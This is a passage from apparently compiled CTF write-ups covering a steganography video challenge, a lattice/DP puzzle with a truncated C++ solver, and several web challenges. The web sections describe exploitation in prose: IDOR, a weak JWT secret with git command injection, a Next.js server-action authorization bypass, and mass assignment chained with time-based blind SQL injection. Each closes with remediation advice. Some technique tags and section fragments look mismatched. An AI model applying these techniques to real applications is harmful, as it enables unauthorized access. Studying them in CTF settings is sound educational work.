3. Solution: #### Challenge Overview `The Ladder Tax` is a multi-stage steganography, tomography, combinatorial optimization, and lattice-cryptanalysis challenge packaged inside a sin
4. C. Missing Information: - Original files removed from disk: `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/` (containing `spec.js

## Solve Script / Commands
```python
#include <bits/stdc++.h>
using namespace std;

static const int N = 43;
static const int LR_MAX = 4;
static const int LD_MAX = 6;
static const int T_MAX = 22;
static const int S_MOD = 11;
static const uint64_t INF = ~0ULL;

// Dimensions: [43][43][5][7][23][2][11]
static const size_t S1 = 11;
static const size_t S2 = 2 * S1;
static const size_t S3 = 23 * S2;
static const size_t S4 = 7 * S3;
static const size_t S5 = 5 * S4;
static const size_t S6 = 43 * S5;
static const size_t TOT = 43 * S6;

inline size_t idx(int r, int c, int lr, int ld, int t, int d, int st) {
    return (size_t)r * S6 + (size_t)c * S5 + (size_t)lr * S4 + (size_t)ld * S3 + (size_t)t * S2 + (size_t)d * S1 + (size_t)st;
}

int main() {
    int M[N][N];
    FILE *f = fopen("/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/grid.txt", "r");
    if (!f) { perror("grid.txt"); return 1; }
    for (int r = 0; r < N; r++)
        for (int c = 0; c < N; c++)
            if (fscanf(f, "%d", &M[r][c]) != 1) return 2;
    fclose(f);

    int stamp[N][N], base_p[N][N], base_s[N][N];
    for (int r = 0; r < N; r++) {
        for (int c = 0; c < N; c++) {
            int v = M[r][c];
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{gr4v17y_h45_n0_jur15d1c710n}
```

## Takeaway
- Original files removed from disk: `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/` (containing `spec.json`, `data.npz`, `grid.txt`, `path.json`, `inner.json`, `solve_dp.cpp`, `solve_hnp.py`, and extracted frame PNGs such as `f18_combo1.png`) are no longer present on the filesystem. - Consolidated filename note: Because `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/BYPASS_CTF_2026_Recovered_Writeups.md` already exists in the workspace containing a writeup from a different challenge (Overlook Milepost), this writeup was exported separately to avoid overwriting it.

---

### The Last Exposure

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** RSA, LSB / Stego, Heap / ROP Pwn

## Objective
The Last Exposure presents a 960-frame uncompressed grayscale DVR capture (footage.avi, 480×270 pal8). While casual playback shows routine surveillance footage with a camera HUD timestamp/capture ID, an audit trailer and recovery headers embedded in the opening and closing frames reveal a cryptographic archive split across matching exposure pairs. Each valid archive block is hidden as subtle ±4 intensity-offset bitmap text in the difference between two frames sharing the same CAP xxxx HUD hash, linked by a SHA-256 hash chain from START TAG 9f07be62 to EXPECTED END TAG 61c61436.

## Triage & Recon
Inspecting D:\CTF\Downloads\The_Last_Exposure.zip locally confirms a single uncompressed/stored-frame AVI container (footage.avi, 124,440,296 bytes). Parsing the RIFF AVI main header (avih) confirms 960 frames at 480×270 resolution (8-bit paletted grayscale pal8, ~129,600 bytes/frame × 960 ≈ 124.4 MB).

## Core Approach
4.1 DVR Recovery Headers (Frames 0–71) & Audit Trailer (Frames 912–959)
Frames 0–71 contain the DVR recovery specification, and frames 912–959 contain the closing audit trailer. Together they define the exact chain parameters and pairing rule:
START TAG: 9f07be62

## Key Steps
1. Executive Summary & Threat/Puzzle Model: The Last Exposure presents a 960-frame uncompressed grayscale DVR capture (footage.avi, 480×270 pal8). While casual playback shows routine surveillance footage with a camera HUD ti
2. Artifact Triage & Container/Filesystem Forensics: Inspecting D:\CTF\Downloads\The_Last_Exposure.zip locally confirms a single uncompressed/stored-frame AVI container (footage.avi, 124,440,296 bytes). Parsing the RIFF AVI main head
3. Step-by-Step Technical Walkthrough: 4.1 DVR Recovery Headers (Frames 0–71) & Audit Trailer (Frames 912–959)
4. Visual Evidence & Screenshot Integration: Figure 3.1 — DVR Recovery Header (frame_0.png) specifying START TAG: 9f07be62, ARCHIVE BLOCK COUNT: 05, and SHA-256 TAG formula.
5. Remediation & Defensive Takeaways: Lossless Frame Sanitization: Re-encode raw/uncompressed surveillance exports with lossy quantization or frame-level normalization when covert-channel sanitization is required.

## Verified Flag
```text
BYPASS_CTF{th3_c4m3r4_n3v3r_bl1nk3d}
```

## Takeaway
Lossless Frame Sanitization: Re-encode raw/uncompressed surveillance exports with lossy quantization or frame-level normalization when covert-channel sanitization is required.
Differential Frame Auditing: Flag near-duplicate frames with identical HUD metadata (CAP-IDs) that exhibit low-amplitude (±4) spatial text differentials.

---

## Web

### Build Games

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, SQLi / Web

## Objective
> 🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. > > Demo account: priya / priya123 > > Flag format: BYPASS_CTF{...} Provided Resources: - Challenge URL: `http://20.207.193.56:8081` - Demo account: `priya` / `priya123` - Original challenge screenshot: `image(20261228-212636).webp` - Recovered solving transcript: `Pasted markdown(20261228-212655).md` - Original login/dashboard terminal output: `Pasted text(3).txt` [Evidence placement: insert the existing challenge screenshot `image(20261228-212636).webp` here. It shows the original title, author, 100-point value, description, demo account and challenge URL. The displayed flag-input text and 85-solves

## Triage & Recon
Analyzed provided Web artifacts.

## Core Approach
#### Challenge Overview Build Games was an authenticated browser arcade with a player leaderboard, score submission and individual profile cards. The objective was to recover the flag from the private staff account. The vulnerability was Insecure Direct Object Reference (IDOR), a form of broken object-level access control in the player-profile route. #### Tools Used - Bash terminal - `curl` — HTTP requests, redirects and cookie persistence - `tee` — saved the authenticated HTML - `grep` — searched the dashboard HTML for routes and relevant elements - `cat` — inspected the cookie jar - `sed` — removed CSS from the subsequent comparison outputs Browser developer tools were suggested initially,

## Key Steps
1. Challenge Description: > 🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. > > Demo account: priya / priya123 > > Flag format: BYPASS_CTF{...} Provided R
2. Solution: #### Challenge Overview Build Games was an authenticated browser arcade with a player leaderboard, score submission and individual profile cards. The objective was to rec
3. C. Missing Information: - Official platform category label and challenge ordering. - Flag submission acceptance screenshot or scoreboard record, if available. - Original standalone HTML and cook
4. D. Recovery Provenance: The challenge description was recovered from the supplied screenshot. The successful methodology, commands and response excerpts were recovered from the supplied conversa

## Verified Flag
```text
BYPASS_CTF{1d0r_pl4y3r_l0ck3r_1d_sw4p}
```

## Takeaway
The challenge description was recovered from the supplied screenshot. The successful methodology, commands and response excerpts were recovered from the supplied conversation transcript and original saved terminal log. Last year's official writeup was used only as a formatting reference. No live challenge infrastructure was accessed or modified, and no screenshots or solution steps were fabricated.

---

### InternalOps

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** Web

## Objective
A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted that it should not trust.

## Triage & Recon
A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted that it should not trust.

## Core Approach
The reported solution identified two related trust-boundary failures in the application: an insecure authentication configuration and unsafe processing of repository settings.

## Key Steps
1. Challenge description: A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted tha
2. Approach: The reported solution identified two related trust-boundary failures in the application: an insecure authentication configuration and unsafe processing of repository sett
3. 1. Authentication weakness: The application reportedly used a predictable fallback JWT signing secret when a deployment-specific secret was not configured. This undermined the authenticity of the to
4. 2. Unsafe repository processing: The repository management feature reportedly incorporated configuration fields into shell-based Git operations without a safe argument boundary. As a result, data supplie
5. 3. Result: The supplied solution records that command results were visible in the application's repository output and that the challenge flag was recovered. Flag: `BYPASS{315ab86e7c

## Verified Flag
```text
BYPASS{315ab86e7c2e336503739613bb7adda1}
```

## Takeaway
- Require a strong, unique signing secret and reject missing or insecure production configuration. - Validate administrative authorization using server-side identity and permission checks. - Avoid shell interpolation when invoking Git or other external programs; use structured arguments with validated inputs. - Run automation services with least privilege and restrict access to sensitive files and command output.

---

### Need To Know

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** ELF / Binary RE, SQLi / Web

## Objective
Need To Know targets a Next.js App Router web application (NorthfallOps) where administrative functionality is enforced only in the client-side UI. Although the /dashboard page conditionally renders an admin panel based on role === "admin", Next.js bundles the underlying Server Action reference into the public client JavaScript chunk /_next/static/chunks/app/dashboard/page-072a1462d7823250.js. Extracting the hardcoded Server Action ID 607f7769e56d192f55e330682d03024a29b94c9d (rotateMasterKey) and invoking it directly via an authenticated POST /dashboard request with the Next-Action header bypasses the UI gate—because the server-side handler lacks an authorization check—and returns the rotated master key JSON containing the flag.

## Triage & Recon
Browsing NorthfallOps as a standard authenticated user grants access to /dashboard, where no admin controls are visible in the DOM. Inspecting loaded Next.js static chunks identifies the dashboard bundle:

## Core Approach
Evidence Retention Note: The live NorthfallOps web instance is offline and browser DevTools captures were not retained on disk, so live UI/network screenshots are intentionally omitted rather than fabricated.
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture)

## Key Steps
1. Executive Summary & Threat/Puzzle Model: Need To Know targets a Next.js App Router web application (NorthfallOps) where administrative functionality is enforced only in the client-side UI. Although the /dashboard page con
2. Artifact Triage & Endpoint/Bundle Enumeration: Browsing NorthfallOps as a standard authenticated user grants access to /dashboard, where no admin controls are visible in the DOM. Inspecting loaded Next.js static chunks identifi
3. Step-by-Step Technical Walkthrough: 4.1 Client-Side Role Gating vs. Exposed Server Action ID
4. Reconstructed Exploit Flow & Evidence Note: Evidence Retention Note: The live NorthfallOps web instance is offline and browser DevTools captures were not retained on disk, so live UI/network screenshots are intentionally omi
5. Remediation & Defensive Takeaways: Enforce Server-Side AuthZ: Every Next.js Server Action is a public HTTP POST endpoint; always validate the authenticated session and user role inside the Server Action function its

## Verified Flag
```text
bypass{f1c7d2bb1aa2a930fc7bf031}
```

## Takeaway
Enforce Server-Side AuthZ: Every Next.js Server Action is a public HTTP POST endpoint; always validate the authenticated session and user role inside the Server Action function itself before executing privileged logic.
Zero Trust in Client Gating: Never rely on UI conditional rendering (role === 'admin') or unguessable action hashes as an access control boundary.

---

### Paper Trail (Vantage Markets) — Web, 250 pts, Author: devjr

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** SQLi / Web

## Objective
Paper Trail (Vantage Markets) is an Express-based paper-trading web application using connect.sid session cookies. An approach-first reconnaissance of the client-side HTML/JS routes reveals a two-part exploit chain: (1) POST /api/register is vulnerable to mass assignment on the role field, allowing creation of an admin account that remains gated behind account activation (403 'account not active'); and (2) POST /api/activation-probe (polled every 20 seconds by the client with {'username':'<user>','probe':'1=1'}) is vulnerable to MySQL time-based blind SQL injection. Binary-searching the 32-character hex activation_token via conditional SLEEP enables account activation via POST /api/activate, an authenticated admin connect.sid login, and flag retrieval from GET /api/admin/flag.

## Triage & Recon
Enumerating the client-side bundles and HTML pages (/tmp/index.html, /tmp/settings.html) maps the complete API surface of the paper-trading application:

## Core Approach
Before isolating the working chain, five alternative hypotheses were tested and ruled out:

## Key Steps
1. Executive Summary: Paper Trail (Vantage Markets) is an Express-based paper-trading web application using connect.sid session cookies. An approach-first reconnaissance of the client-side HTML/JS route
2. Reconnaissance & Endpoint Surface: Enumerating the client-side bundles and HTML pages (/tmp/index.html, /tmp/settings.html) maps the complete API surface of the paper-trading application:
3. Failed Hypotheses & Dead-End Ledger: Before isolating the working chain, five alternative hypotheses were tested and ruled out:
4. Step-by-Step Technical Walkthrough: 4.1 Mass-Assignment Privilege Escalation (POST /api/register)
5. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): Mass Assignment, Blind SQLi on /api/activation-probe & Admin Flag Retrieval.

## Verified Flag
```text
bypass{f5b39799929fb13f268d5c13}
```

## Takeaway
Strict Registration Allowlisting: Explicitly allowlist user-supplied fields on POST /api/register (username, email, password) and hardcode role='user' server-side so callers can never inject privileged roles.
Parameterized Queries: Eliminate dynamic SQL string interpolation in /api/activation-probe; use parameterized prepared statements or server-side boolean checks without client-supplied SQL fragments.
Server-Side RBAC & Activation Controls: Enforce server-side RBAC, rate-limit activation endpoints, and avoid exposing internal activation probes that reflect database state.

---
